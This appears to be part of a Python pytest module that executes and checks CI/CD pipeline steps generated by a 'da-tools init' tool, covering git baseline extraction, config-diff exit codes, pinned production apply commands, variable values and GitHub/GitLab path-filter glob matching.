    ⛔ This is the first thing in this file that EXECUTES generated shell, and
    the gap it closes is why #1358 shipped: every other assertion reads the
    text. Measured against the pre-fix step, the first three states below all
    produced **exit 0 and an empty baseline** — including `normal`, where the
    base commit and the config directory were both present. So the ticket's
    stated cause (a shallow clone) was only half of it: `tar -x -C
    .output/base/` ran before anything created `.output/base`, and the `||`
    arm then made an empty directory and exited 0. Fixing `fetch-depth` alone
    would have left `normal` broken, with nothing to say so.

    The states:

    * ``normal`` — base commit present, config present at base: extract it.
    * ``first_import`` — base commit present, no config yet: legitimately
      empty, proceed, and say why.
    * ``base_not_in_clone`` — the object is missing: a fault. Comparing
      against nothing here is the failure `docs/internal/lint-policy.md` calls
      pretending to be diff-aware, so it must be loud.
    * ``export_ignored_all`` — both lookups pass and `git archive` succeeds
      while producing nothing, because it honours `.gitattributes
      export-ignore` and `git cat-file` does not. Only a post-condition on
      what arrived can see this.
    * ``export_ignored_partial`` — one file of two. Separates "the expected
      set is derived from `git ls-tree`" from "the expected count happens to
      match this fixture", which a single-file fixture could not.
    * ``symlink_in_config_dir`` — a REVERSE control: healthy input that must
      NOT fail. `git ls-tree` lists a symlink and `find -type f` does not, so
      the first version of the post-condition failed a repository whose
      extraction was completely correct. Skipped where the host cannot create
      symlinks; it runs on Linux CI, which is where it matters.

    ⚠️ ``base_not_in_clone`` is simulated with an all-zero sha rather than by
    building a real shallow clone. The predicate under test is "is this object
    in the store", which is what a shallow clone breaks; the simpler fixture
    exercises the same branch and does not depend on how a given git version
    fetches.
    """
    root = generated[("github", "kustomize")]
    step, wf_env, job_env = _extract_step(root, _BASELINE_STEP)

    if symlink and not _symlinks_usable(tmp_path):
        pytest.skip("this host cannot create symlinks (Windows without "
                    "Developer Mode / SeCreateSymbolicLinkPrivilege)")

    work = tmp_path / state
    real_base = _synthetic_repo(
        work, base_has_config=base_has_config, export_ignore=export_ignore,
        symlink=symlink, submodule=(state == "config_dir_is_a_submodule"))
    base_sha = real_base if base_exists else "0" * 40

    overrides = ({"CONFIG_DIR": wf_env["CONFIG_DIR"] + "/"}
                 if state == "config_dir_trailing_slash" else None)
    p = _run_generated_step(step, wf_env, job_env, work, base_sha,
                            env_overrides=overrides)

    config_dir = wf_env["CONFIG_DIR"]
    baseline_dir = work / ".output" / "base" / config_dir
    got_files = sorted(f.name for f in baseline_dir.glob("*")) \
        if baseline_dir.is_dir() else []

    assert p.returncode == want_rc, (
        f"{state}: expected rc={want_rc}, got {p.returncode}.\n"
        f"stdout={p.stdout[-600:]}\nstderr={p.stderr[-600:]}"
    )
    assert got_files == want_files, (
        f"{state}: expected baseline {want_files}, got {got_files}. "
        "An unexpectedly empty baseline makes config-diff report every tenant "
        "as added, which reads as a real finding."
    )
    if want_files:
        # Content, not just the name. The file exists under both the base and
        # the head commit, so a name-only oracle cannot tell "archived the
        # base" from "archived whatever was checked out".
        body = (baseline_dir / want_files[0]).read_text(encoding="utf-8")
        assert f'"{_BASE_CPU}"' in body and f'"{_HEAD_CPU}"' not in body, (
            f"{state}: the baseline holds the wrong revision of "
            f"{want_files[0]}. Expected the value from the base commit "
            f"({_BASE_CPU}); got:\n{body}"
        )
    if state == "base_not_in_clone":
        # ⛔ Both causes, not just one. A single-cause message ("the checkout
        # step needs fetch-depth: 0") is what this step shipped first, and it
        # sends an operator to change a setting the generated workflow already
        # sets — two unrelated causes collapsing into one instruction, which
        # is the same defect this step exists to remove, moved to the
        # diagnostics. Asserting only "fetch-depth" was satisfied by that
        # rejected message, so it constrained nothing.
        for cause in ("checkout", "rewritten"):
            assert cause in p.stdout, (
                f"the failure must name the {cause!r} cause; a message that "
                f"offers only one leaves the other unactionable. "
                f"got {p.stdout[-400:]!r}"
            )
    if state == "first_import":
        assert "first import" in p.stdout, (
            "an empty baseline that IS correct must say so, or the resulting "
            f"all-added report looks like the bug; got {p.stdout[-300:]!r}"
        )
    if state.startswith("export_ignored"):
        # The point is that the rule had NO effect. `want_files` above already
        # asserts the full set arrived; this pins the silence too, so a future
        # switch back to `git archive` cannot pass by adding a warning.
        assert p.stdout.strip() == "", (
            "an export-ignore rule must not change the baseline at all now "
            "that extraction goes through the index. Any output here means "
            f"the extraction path changed; got {p.stdout[-400:]!r}"
        )
    if state == "config_dir_is_a_submodule":
        assert "not a directory" in p.stdout, (
            "a gitlink at the config path must be a loud fault: the tree "
            "lookup used to resolve the commit it points at, which is absent "
            "here by definition, and the fault was filed as a first import. "
            f"got {p.stdout[-400:]!r}"
        )


# `flips` records the MEASURED counterfactual: whether the shipped step reaches
# a different outcome than the bare `docker run ... > report` this replaced.
# Five of these seven states are NOT new detection — `bash -e` already aborted
# the step on any non-zero status, so they were loud before. What the `rc > 1`
# branch buys there is a MESSAGE naming the cause, which matters but is a
# smaller claim than "now caught". Writing that down because the first draft of
# this PR's commit message claimed the guard was new detection, and the
# measurement below is what corrected it.
@pytest.mark.skipif(
    any(shutil.which(t) is None for t in _SHELL_TOOLS),
    reason=f"executing the generated step needs {_SHELL_TOOLS} on PATH",
)
@pytest.mark.parametrize("state,rc,report,want_rc,want_in_stdout,flips", [
    # ⭐ THE fix. config-diff signals "changes detected" with exit 1, and this
    # job runs on every PR that touches conf.d/ — so before this change the
    # step failed on the ordinary case, and `Post PR comment` (which inherits
    # an implicit success()) never ran. The blast-radius comment #1358 is about
    # could not be posted at all on any PR that actually changed config.
    # The payload is opaque to the step, which only moves bytes — so it names
    # no tenant (dev-rules #2). What matters is only that it is non-empty.
    ("changes_detected", 1, "# Blast radius\n\n- 1 tenant changed\n", 0, "",
     True),
    # ⭐ The other flip: exit 0 with nothing on stdout used to SUCCEED, and an
    # empty file went on to the comment step.
    ("zero_but_empty_report", 0, "", 1, "empty report", True),
    ("no_changes", 0, "# No configuration changes\n", 0, "", False),
    # Already loud before this change (bash -e). Pinned for the MESSAGE.
    ("caller_error", 2, "", 2, "expected 0 or 1", False),
    ("image_pull_failed", 125, "", 125, "expected 0 or 1", False),
    ("oom_killed", 137, "", 137, "expected 0 or 1", False),
    # Exit 1 with an empty report: an unknown subcommand leaves the entrypoint
    # exiting 1, which by status alone is indistinguishable from "changes
    # detected". The status was already fatal before; what is new is that the
    # step now distinguishes the two at all, via the report.
    ("one_but_empty_report", 1, "", 1, "empty report", False),
    # ⭐ The head side had the same hole the baseline side did, and the guard
    # added above for the EMPTY report is what let it through: with CONFIG_DIR
    # naming a path that is not in the repo, both `-v` mounts materialise as
    # empty directories (a bind mount creates a missing host path rather than
    # failing), the tool exits 0, and it prints a 322-byte "no changes"
    # report — non-empty, so `[ ! -s ]` passes it and the comment publishes.
    # Green and silent on every future run. The stub's rc/report here are
    # deliberately the SUCCESS shape: the step must fail before reaching them.
    ("head_config_dir_missing", 0, "# No configuration changes\n", 1,
     "does not exist in this pull request", True),
])
def test_generated_blast_radius_step_honours_the_exit_contract(
    generated, tmp_path, state, rc, report, want_rc, want_in_stdout, flips,
) -> None:
    """Execute the shipped `Config diff (blast radius)` step against a stub.

    ⛔ Until this existed, the two guards in that step had no executing
    coverage anywhere in the tree — their only pin was the verbatim text in
    `_EXPECTED_GH_GENERATE`, and a text pin proves the body was not EDITED, not
    that it is CORRECT. That is the same gap that let #1358 ship: this module's
    own header used to state that it does not execute the shell it generates.

    The stub stands in for `docker` only. It cannot check that the mounts are
    right — that needs a real daemon and a real image — so this test is scoped
    to the contract the step applies to whatever the tool returns.
    """
    step, wf_env, job_env = _extract_step(generated[("github", "kustomize")],
                                          "Config diff (blast radius)")
    work = tmp_path / state
    # A real checkout: the step reads the base commit's time (`--at`, ADR-204).
    base_sha = _synthetic_repo(work, base_has_config=True)
    # A head commit years later, so the base's time cannot pass for the head's.
    subprocess.run(["git", "-c", "commit.gpgsign=false", "-c", "core.hooksPath=",
                    "commit", "-q", "--allow-empty", "-m", "later"], cwd=work, check=True,
                   env={**os.environ, "GIT_COMMITTER_DATE": "2030-01-01T00:00:00+00:00"}, timeout=60)
    assert wf_env["CONFIG_DIR"].rstrip("/") == "conf.d", wf_env  # what the repo holds
    if state == "head_config_dir_missing":
        # What `actions/checkout` would have put there is there for every
        # other state, so the head-side guard is satisfied and each case
        # exercises the contract it is actually about — and NOT for the one
        # state that is about the guard itself.
        shutil.rmtree(work / "conf.d")
    p = _run_generated_step(
        step, wf_env, job_env, work, base_sha=base_sha,
        stub_docker=(rc, report),
    )
    assert p.returncode == want_rc, (
        f"[{state}] config-diff exited {rc} with a "
        f"{'non-empty' if report else 'empty'} report, so the step should exit "
        f"{want_rc}; it exited {p.returncode}.\n"
        f"stdout: {p.stdout[-600:]!r}\nstderr: {p.stderr[-600:]!r}"
    )
    if want_in_stdout:
        assert want_in_stdout in p.stdout, (
            f"[{state}] the step failed as required but its ::error:: does not "
            f"say why — {want_in_stdout!r} is not in {p.stdout[-600:]!r}. An "
            "operator reading only the annotation has to guess between an "
            "image problem and a config problem."
        )
    args = work / "_stub_args"
    if state != "head_config_dir_missing":
        argv = args.read_text(encoding="utf-8").splitlines()
        assert argv[argv.index("--at") + 1] == _git(work, "show", "-s", "--format=%cI", base_sha), argv
    published = work / ".output" / "blast-radius.md"
    if want_rc == 0:
        # The comment step runs only on success, so on this path the file IS
        # the customer-visible artifact. Asserting the exit status alone would
        # pass just as happily on a step that truncated it.
        assert published.read_text(encoding="utf-8") == report, (
            f"[{state}] the step succeeded but the report handed to the "
            "comment step is not what the tool produced."
        )


def test_generated_blast_radius_step_leaves_out_at_for_an_older_image(generated, tmp_path) -> None:
    """An image whose config-diff does not list `--at` (up to v2.9.0) rejects
    it with exit 2: the step must not pass it then, and must pass it otherwise
    (the exit-contract cases above)."""
    step, wf_env, job_env = _extract_step(generated[("github", "kustomize")],
                                          "Config diff (blast radius)")
    work = tmp_path / "old-image"
    base_sha = _synthetic_repo(work, base_has_config=True)
    p = _run_generated_step(step, wf_env, job_env, work, base_sha=base_sha,
                            stub_docker=(0, "# Config Diff Report\n\nno changes\n"),
                            stub_help="  --old-dir OLD_DIR\n  --new-dir NEW_DIR\n  --format\n")
    assert p.returncode == 0, (p.stdout, p.stderr)
    argv = (work / "_stub_args").read_text(encoding="utf-8").splitlines()
    assert "config-diff" in argv and "--at" not in argv, argv


def test_the_apply_pins_cover_every_deploy_method() -> None:
    """⛔ Anti-vacuity floor, derived from the parser rather than from the pins.

    Both tables are consumed by `[deploy]` lookup, so a deploy method that is
    missing from them would simply never be graded — the silent-retirement
    shape this file has been bitten by before (`_expected_gl_job_rules`,
    `_NEEDS`). Keying the floor off `DEPLOY_CHOICES` means adding a deploy
    method to the CLI forces a decision about its apply body.
    """
    for label, table in (("GitHub", _EXPECTED_GH_APPLY),
                         ("GitLab", _EXPECTED_GL_APPLY)):
        assert set(table) == set(DEPLOY_CHOICES), (
            f"the {label} apply pin covers {sorted(table)} but the CLI offers "
            f"{sorted(DEPLOY_CHOICES)} — an unpinned deploy method ships its "
            "production apply path with nothing checking it."
        )
        for deploy, commands in table.items():
            assert commands, (
                f"the {label} apply pin for {deploy!r} is empty, which grades "
                "every possible body as correct."
            )


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_apply_stage_body_is_pinned_on_both_legs(generated, ci, deploy) -> None:
    """The production apply path is the highest-consequence text we generate.

    It runs `kubectl apply` / `helm upgrade` / `argocd app sync --prune` against
    a cluster under `environment: production`. Everything else this file asserts
    is about whether that stage RUNS; this is the only thing asserting WHAT it
    runs.
    """
    root = generated[(ci, deploy)]

    if ci in ("github", "both"):
        wf = load_workflow(root / _GH_WORKFLOW)
        got: list[str] = []
        for step in wf["jobs"]["apply"]["steps"]:
            if "run" in step:
                got.extend(_normalized_commands(str(step["run"])))
        assert got == _EXPECTED_GH_APPLY[deploy], (
            f"the GitHub apply body for --deploy {deploy} changed.\n"
            f"  expected: {_EXPECTED_GH_APPLY[deploy]}\n"
            f"  got:      {got}\n"
            "This is a production cluster write. If the change is intended, "
            "update the pin in the same commit and say why in the message — do "
            "not loosen the comparison."
        )

    if ci in ("gitlab", "both"):
        pipe = yaml.safe_load((root / _GL_PIPELINE).read_text(encoding="utf-8"))
        got_gl = {
            name: [c for line in body.get("script", [])
                   for c in _normalized_commands(str(line))]
            for name, body in pipe.items()
            if isinstance(body, dict) and body.get("stage") == "apply"
        }
        assert got_gl == _EXPECTED_GL_APPLY[deploy], (
            f"the GitLab apply body for --deploy {deploy} changed.\n"
            f"  expected: {_EXPECTED_GL_APPLY[deploy]}\n"
            f"  got:      {got_gl}\n"
            "Same reasoning as the GitHub leg above."
        )


# ⛔ Deliberately NOT the fixture's namespace, and not the CLI default. If this
# test ran on `monitoring`, a generator that hard-coded the string instead of
# threading the --namespace argument through would still satisfy it — the
# assertion would be comparing the default to itself. A value that could only
# have arrived by being passed in is what makes the check mean anything.
_PROBE_NAMESPACE = "da-probe-ns"


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_declared_variable_values_match_their_source(tmp_path, ci, deploy) -> None:
    """Every knob the pipeline DECLARES must carry the value its source says.

    ⛔ An earlier round wired these knobs up so that a declared variable is
    always read by something (the #1361 dead-knob class). That check is about
    the NAME. Nothing looked at the VALUE, and a wrong value fails in the
    quietest possible direction: measured, changing `CONFIG_DIR: conf.d` to
    `configs` on BOTH legs left the suite green while `run_init` still wrote only
    `conf.d/`. The GitHub leg mounts
    ``-v ${{ github.workspace }}/${{ env.CONFIG_DIR }}:/data/conf.d:ro`` and
    docker CREATES a missing bind source as an empty directory, so Stage 1 then
    validates nothing and says so approvingly — measured directly on the
    v2.9.0 image: `validate-config --config-dir <empty dir>` exits 0 with
    `Result: PASS`, while a genuinely absent directory exits 2. The customer's
    only gate goes green having read zero files. (From #2115 the source FAILs
    the profiles row on an empty dir, exit 1 — still not a message that says
    CONFIG_DIR is wrong, and the image a customer pins may be older.)

    Both expectations are DERIVED, not transcribed: the config directory comes
    from walking what `run_init` actually wrote, and the namespace from the
    config that fixture was built with.
    """
    root = tmp_path / "out"
    _init_generate.run_init(
        {
            "ci": ci,
            "deploy": deploy,
            "rule_packs": ["mariadb"],
            "tenants": ["db-a"],
            "namespace": _PROBE_NAMESPACE,
            "da_tools_image": "ghcr.io/vencil/da-tools:latest",
        },
        str(root),
    )
    written = _files_written(root)

    holders = {p.rsplit("/", 1)[0] for p in written if p.endswith("_defaults.yaml")}
    assert len(holders) == 1, (
        f"expected exactly one directory to hold _defaults.yaml, got {holders}"
    )
    config_dir = holders.pop()

    checked = 0
    if ci in ("github", "both"):
        wf = load_workflow(root / _GH_WORKFLOW)
        env = wf.get("env") or {}
        assert env.get("CONFIG_DIR") == config_dir, (
            f"GitHub leg declares CONFIG_DIR={env.get('CONFIG_DIR')!r} but "
            f"`da-tools init` wrote the tenant config into {config_dir!r}. The "
            "workflow mounts that path into the validator; a wrong value is a "
            "green Stage 1 over an empty directory, not a red one."
        )
        checked += 1
        if "MONITORING_NS" in env:
            assert env["MONITORING_NS"] == _PROBE_NAMESPACE, (
                f"GitHub leg declares MONITORING_NS={env['MONITORING_NS']!r}, "
                f"expected the namespace init was given "
                f"({_PROBE_NAMESPACE!r})."
            )
            checked += 1

    if ci in ("gitlab", "both"):
        pipe = yaml.safe_load((root / _GL_PIPELINE).read_text(encoding="utf-8"))
        variables = pipe.get("variables") or {}
        assert variables.get("CONFIG_DIR") == config_dir, (
            f"GitLab leg declares CONFIG_DIR={variables.get('CONFIG_DIR')!r} "
            f"but `da-tools init` wrote the tenant config into {config_dir!r}."
        )
        checked += 1
        if "MONITORING_NS" in variables:
            assert variables["MONITORING_NS"] == _PROBE_NAMESPACE, (
                f"GitLab leg declares "
                f"MONITORING_NS={variables['MONITORING_NS']!r}, expected "
                f"{_PROBE_NAMESPACE!r}."
            )
            checked += 1

    # Anti-vacuity floor. ⛔ An earlier version of this comment claimed it caught
    # "the generators stop emitting an env:/variables: block at all" — that is
    # NOT what it does, and stating it wrongly is worse than not stating it,
    # because the next reader may weaken the assertions above believing the
    # floor backstops them. The CONFIG_DIR comparisons are unconditional, so a
    # missing key already fails there (`env.get(...)` returns None, measured:
    # red). What this floor actually catches is narrower: a future edit that
    # wraps BOTH legs' checks in `if "X" in env:` the way MONITORING_NS is
    # wrapped, at which point every assertion becomes skippable and the test
    # would pass having compared nothing.
    assert checked >= 1, (
        f"--ci {ci} --deploy {deploy} produced no declared variable to check — "
        "every comparison above was skipped, so this test verified nothing."
    )


def test_every_include_snippet_we_show_a_customer_parses_as_yaml() -> None:
    """⛔ An `include:` we tell a customer to paste must be valid YAML.

    The portal wizard used to describe the root shell inline as
    `include: - local: .gitlab-ci.d/dynamic-alerting.yml` — one line, and NOT
    valid YAML: `yaml.safe_load` rejects it with "sequence entries are not
    allowed here". A reader who pasted it into their root `.gitlab-ci.yml`
    got a file GitLab cannot parse, so their ENTIRE pipeline stops loading —
    strictly worse than the unwired state the instruction exists to fix.

    ⛔ Scanned across BOTH customer-facing surfaces, because the CLI and the
    wizard are two producers of the same instruction and only one of them was
    wrong. Reverting the wizard fix left the suite green (no control existed);
    this is that control, written at the level of the CLASS rather than the
    one line that was reported.

    The check is derived, not a denylist: find every `include:` that is
    followed by `- local:` ON THE SAME LINE, which is precisely the shape YAML
    rejects. A correctly rendered two-line block cannot match.
    """
    # ⛔ `[^\S\n]` (blank-but-not-newline), NOT `\s`. `\s` matches newlines, so
    # `include:\s*-\s*local:` also matches the CORRECT two-line block — the
    # guard would then flag the very shape it exists to require. Caught by the
    # anti-vacuity assertions below, which is what they are for.
    same_line = re.compile(r"include:[^\S\n]*-[^\S\n]*local:")
    # The CLI is init_project.py plus its `_init_*` siblings: the include
    # text lives in _init_ci_gitlab.py, so the scan must cover every part.
    ops = _REPO_ROOT / "scripts/tools/ops"
    surfaces = [
        _REPO_ROOT / "tools/portal/src/interactive/tools/cicd-setup-wizard.jsx",
        ops / "init_project.py",
        *sorted(ops.glob("_init_*.py")),
    ]
    offenders = {}
    for path in surfaces:
        if not path.is_file():
            continue
        hits = [ln.strip()[:140]
                for ln in path.read_text(encoding="utf-8").splitlines()
                if same_line.search(ln)]
        if hits:
            offenders[path.name] = hits
    assert not offenders, (
        "the folded one-line include form appears in a customer-facing "
        "source. It is not valid YAML, so pasting it stops the whole pipeline "
        "from loading.\n"
        "⛔ This guard reads the SOURCE TEXT and cannot tell a rendered "
        "snippet from prose that merely quotes the bad form — including a "
        "comment or a warning that names it. That is deliberate: the rule "
        "this codebase enforces is 'never write the folded literal anywhere', "
        "because a reader who copies from a warning is just as broken as one "
        "who copies from an example. If you are warning about it, describe "
        "the shape in words instead of spelling it out.\n"
        f"{offenders}")

    # Anti-vacuity: the detector must actually fire on the bad shape, or the
    # assertion above is satisfied by a regex that never matches anything.
    assert same_line.search("include: - local: .gitlab-ci.d/x.yml")
    assert not same_line.search("include:\n  - local: .gitlab-ci.d/x.yml")
    # And the shape it rejects really is invalid YAML, while the two-line form
    # really is valid — the premise this whole guard rests on.
    with pytest.raises(yaml.YAMLError):
        yaml.safe_load("include: - local: .gitlab-ci.d/x.yml\n")
    assert yaml.safe_load("include:\n  - local: .gitlab-ci.d/x.yml\n") == {
        "include": [{"local": ".gitlab-ci.d/x.yml"}]}


@_needs_node
@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_portal_file_tree_matches_what_init_writes(
    tmp_path, generated, ci, deploy,
) -> None:
    """The wizard's file tree is a claim about the CLI, so hold it to the CLI.

    ⛔ This is the assertion that was missing when the wizard promised
    ``kustomize/`` and ``argocd/`` for ``--deploy argocd``. ``run_init``
    scaffolds deployment files for ``--deploy kustomize`` ONLY, so the argocd
    user was shown two directories that never arrive — and the portal's own
    Vitest suite pinned the wrong answer in place (``emits argocd/ ONLY when
    deploy=argocd``), which is why five rounds of review over these two
    generators never surfaced it: every existing test agreed with the wizard.
    Measured before this test existed: with the old tree restored, the full
    file ran green.

    Both sides are read from the artifact — the portal's exported path list and
    a walk of the directory run_init really wrote — so neither can be satisfied
    by a generator that merely *says* the right thing.
    """
    claimed = set(json.loads(_call_portal(
        tmp_path,
        "cicdGeneratedPaths",
        {"ci": ci, "deploy": deploy, "tenants": ["db-a"], "packs": ["mariadb"]},
    )))
    actual = _files_written(generated[(ci, deploy)])

    assert _ALWAYS_WRITTEN <= actual, (
        f"run_init wrote {sorted(actual)} for --ci {ci} --deploy {deploy} — "
        "too little to compare against; check the fixture, not the wizard."
    )
    assert claimed == actual, (
        f"the CI/CD wizard's file tree disagrees with `da-tools init --ci {ci} "
        f"--deploy {deploy}`.\n"
        f"  promised by the wizard, never written: {sorted(claimed - actual)}\n"
        f"  written by the CLI, not shown: {sorted(actual - claimed)}\n"
        "The wizard is the copy; edit cicdGeneratedPaths in generators.js "
        "Do NOT silence this by widening the "
        "comparison — the whole point is that the two must be equal."
    )


if __name__ == "__main__":
    raise SystemExit(pytest.main([__file__, "-v"]))


class TestGitHubLegDefectsFoundInRoundSeven:
    """第七輪盲審 lens W：四個既有缺陷各自讓一段出貨的 pipeline 不能用。

    共同形狀：**同一個危害在這份檔案的別處已經被處理過了**，只是沒套到這幾個
    位置——所以修法是把既有的作法補齊，不是發明新的。
    """

    def _gh(self, deploy: str) -> dict:
        return yaml.safe_load(_init_ci_github._gen_github_actions(
            'monitoring', 'ghcr.io/vencil/da-tools:latest', deploy))

    @pytest.mark.parametrize('deploy', DEPLOY_CHOICES)
    def test_stage_one_refuses_a_config_dir_that_is_not_there(self, deploy):
        """⛔ `docker -v` 會**建立**不存在的 host 路徑而不是失敗。

        於是一個指錯（或搬走）的 `CONFIG_DIR` 掛進來的是空目錄，
        `validate-config` 解析 0 個檔案、印 `Result: PASS`、exit 0——一個永遠
        綠而且什麼都沒驗的 required check。實測：

            $ docker run --rm -v /tmp/ws2/conf.d:/data/conf.d:ro img ls /data/conf.d
            []                       # 而且 /tmp/ws2/conf.d 是 docker 剛建的
            $ validate_config.py --config-dir /tmp/emptyconf
            Total: 5 checks | 5 pass | 0 warn | 0 fail   →   rc=0

        config-diff 那一步 170 行後就帶著這個守衛（註解自己寫「a blast-radius
        gate that is green and silent forever」），Stage 1 沒有——而 Stage 1 是
        更糟的那半，因為 PR 上連一個提示都沒有。
        """
        steps = self._gh(deploy)['jobs']['validate']['steps']
        body = next(s['run'] for s in steps
                    if s.get('name', '').startswith('Validate config'))
        assert 'if [ ! -d "${{ env.CONFIG_DIR }}" ]; then' in body, (
            f'{deploy}: Stage 1 沒有 CONFIG_DIR 存在性守衛——掛進空目錄之後'
            f'它會綠著什麼都不驗。\n{body}')
        assert '::error::' in body and 'exit 1' in body, body

    # ⛔ A test was REMOVED here, and this note is the record:
    # `test_the_argocd_apply_job_has_the_cli_it_invokes` pinned the fix from
    # #1350 — `--deploy argocd`'s GitHub apply job had to carry
    # `container: quay.io/argoproj/argocd:v3.5.0` with `options: --user root`,
    # because `ubuntu-latest` ships no `argocd` and the job exited 127 on every
    # dispatch. That method is retired (#1351), so the job it graded no longer
    # exists and the pin it compared against is gone from the generator.
    # ⚠️ This is a fix being withdrawn WITH the thing it fixed, not a guard
    # being relaxed: #1350 stays closed, and nothing that still ships lost a
    # check. What replaced it is the refusal in both `_build_*_apply_stage` —
    # an unknown `--deploy` raises instead of falling through to a branch that
    # looks plausible, which is the class of defect #1350 came from.

    @pytest.mark.parametrize('deploy', DEPLOY_CHOICES)
    def test_generate_routes_step_has_no_writable_mount_and_no_dead_output(self, deploy):
        """#1423：這一步以前掛 `/data/output` 可寫、傳
        `-o /data/output/alertmanager-routes.yaml --validate`——但 `--validate`
        在用到 `-o` 之前就 return，檔案從來不存在，也沒有任何 step 讀它或
        upload 它；那個可寫 bind mount 只是一個等著爆的權限面（映像
        `USER nonroot`、目錄是 runner 的）。#1650 之後工具對 `-o` + `--validate`
        直接結束碼 2，所以舊組合會讓客戶每個 PR 都紅。

        本測試釘的是「拿掉」：沒有 `-o`、沒有 `/data/output`、也就不需要
        `--user`（它原本的理由就是那個可寫 mount）。對照組在下一步：config-diff
        仍在 **host** 上重導向進 `.output/`，所以 `mkdir -p .output` 保留。
        """
        steps = self._gh(deploy)['jobs']['generate']['steps']
        raw = next(s['run'] for s in steps
                   if s.get('name') == 'Generate Alertmanager routes')
        # Command lines only: the step's comment EXPLAINS what was removed,
        # and naming the removed tokens there must not read as their return.
        body = '\n'.join(ln for ln in raw.splitlines()
                         if not ln.lstrip().startswith('#'))
        assert '-o ' not in body and 'alertmanager-routes.yaml' not in body, (
            f'{deploy}: generate-routes 又帶了 -o——--validate 永遠不會寫它。'
            f'\n{body}')
        assert '/data/output' not in body, (
            f'{deploy}: generate-routes 又掛了可寫的 /data/output——沒有東西會寫它。'
            f'\n{body}')
        assert '--user' not in body, (
            f'{deploy}: 沒有可寫 mount 就不該有 --user。\n{body}')
        assert '--validate' in body and ':/data/conf.d:ro' in body, body
        # 對照組：blast-radius 仍靠 host 端重導向落地，所以 .output 還在。
        # ⛔ Match the COMMAND, not the word: the generate-routes comment
        # above mentions "the config-diff step below" and matched first.
        diff_body = next(s['run'] for s in steps
                         if 'config-diff --old-dir' in str(s.get('run', '')))
        assert '> .output/blast-radius.md' in diff_body, diff_body

    @pytest.mark.parametrize('deploy', DEPLOY_CHOICES)
    def test_the_push_leg_watches_the_same_trees_as_the_pr_leg(self, deploy):
        """⛔ `push` 原本只看 `conf.d/**`，`pull_request` 看三棵樹。

        而 `validate` 裡的自訂規則治理 lint 掃的是 `rule-packs/custom`——所以一個
        允許直推預設分支的 repo，對以那種方式推上來的租戶自撰 PromQL 完全沒有
        lint。兩者相等是刻意的：只改其中一個就會再漂開。
        """
        on = self._gh(deploy)
        on = on[True] if True in on else on['on']
        assert on['push']['paths'] == on['pull_request']['paths'], (
            f"{deploy}: push 與 pull_request 的 paths 不一致——"
            f"push={on['push']['paths']} pr={on['pull_request']['paths']}")


# ============================================================
# ── 5b. Do the trigger filters match what the artifact touches? (#1473) ──
# ============================================================
#
# ⛔ The criterion is "would editing this file create a job", never "does the
# `paths:` list look right". Issue 1473 shipped both halves of getting that
# wrong at once, and a list comparison written from the same wrong list sees
# neither half:
#   * a DEAD entry — `kustomize/**` under `--deploy helm` / `--deploy argocd`,
#     which (at the default `--config-source`) write no `kustomize/` tree. It
#     can never match, and it makes helm mode read as kustomize-related.
#   * a MISSING entry — `environments/**` on NEITHER leg, while the helm apply
#     step reads `-f environments/prod/values.yaml`. A customer editing that
#     one file matched nothing, so ZERO jobs were created and the pull request
#     / merge request went green having validated nothing — issue 1357's
#     failure shape, moved onto the helm trigger.
#
# Both directions are graded below, and from the ARTIFACT plus the file tree
# `run_init` actually wrote — not from `_init_ci_common._ci_trigger_trees`, which would be
# the derivation asserting that it equals itself.


def _gha_path_matches(pattern: str, target: str) -> bool:
    """GitHub Actions path-filter semantics: `**` spans `/`, `*` does not.

    ⚠️ A second copy of this translator lives in
    tests/ops/test_nightly_scan_matrix_drift.py, and that is deliberate: that
    one grades THIS platform's own workflows, this one grades the customer
    artifact, and importing four lines across two otherwise-unrelated test
    modules couples them for no gain. Both are stricter than minimatch in the
    same direction — `**` here does not collapse to zero directories — and that
    direction can only produce a false "not covered" (a nuisance red), never a
    false "covered" (the dangerous one).
    """
    rx = re.escape(pattern).replace(r"\*\*", "\x00").replace(r"\*", "[^/]*")
    return re.fullmatch(rx.replace("\x00", ".*"), target) is not None


def _gitlab_changes_matches(pattern: str, target: str) -> bool:
    """GitLab `rules:changes` semantics, modelled against Ruby's own fnmatch.

    GitLab matches with `File.fnmatch?(pattern, path, File::FNM_PATHNAME |
    File::FNM_DOTMATCH | File::FNM_EXTGLOB)`. Under `FNM_PATHNAME` only a `**/`
    SEGMENT recurses; a `**` NOT followed by `/` is two ordinary `*`s and cannot
    cross `/`. Both halves are measured against the real interpreter, not read
    off the docs — `_GITLAB_FNMATCH_CASES` below is that table, and
    `test_the_gitlab_glob_model_agrees_with_rubys_own_fnmatch` re-derives it
    from `ruby` when one is installed.

    ⛔ An earlier version mapped the bare `**` to `.*`, which made this helper
    call `environments/**` a MATCH for `environments/prod/values.yaml` while
    Ruby calls it a miss. That is a false "covered" — the one direction that
    lets the issue-1473 ② guard pass green on exactly the regression it exists
    to catch, because the helm apply step's values path is the path it grades.
    Found by CodeRabbit on PR 1916 and confirmed against `ruby 3.3.6`.

    ⛔ NOT symmetric with `_gha_path_matches`, and aligning them would
    re-introduce the bug: GitHub's filter syntax says `**` matches any
    character INCLUDING `/`, so `.*` is right there and wrong here. The two
    platforms spell the same tree differently for this reason.

    ⚠️ Modelled, not exhaustive: character classes and `EXTGLOB` alternation are
    not implemented. Nothing this generator emits uses either, and the pinned
    table is what keeps this model from drifting away from Ruby again.
    """
    rx = (re.escape(pattern)
          .replace(r"\*\*/", "\x00")
          .replace(r"\*", "[^/]*"))
    return re.fullmatch(rx.replace("\x00", "(?:[^/]+/)*"), target) is not None


# ⛔ Measured with `ruby -e 'File.fnmatch(p, t, File::FNM_PATHNAME |
# File::FNM_DOTMATCH | File::FNM_EXTGLOB)'` on ruby 3.3.6 — the three flags
# GitLab passes. Two rows carry the whole point and neither is decoration:
#   * `conf.d/**` vs `conf.d/db-a.yaml` is TRUE. The bare form is not inert, so
#     "`/**` matches nothing" is the wrong reason to prefer `/**/*`;
#   * `conf.d/**` vs `conf.d/nested/x.yaml` is FALSE, and that IS the reason —
#     the bare form does not recurse, so a nested tenant file is invisible.
# The `environments/**` row is the one that caught the `.*` model.
_GITLAB_FNMATCH_CASES = (
    ("conf.d/**", "conf.d/db-a.yaml", True),
    ("conf.d/**", "conf.d/nested/x.yaml", False),
    ("conf.d/**/*", "conf.d/db-a.yaml", True),
    ("conf.d/**/*", "conf.d/nested/x.yaml", True),
    ("environments/**", "environments/prod/values.yaml", False),
    ("environments/**/*", "environments/prod/values.yaml", True),
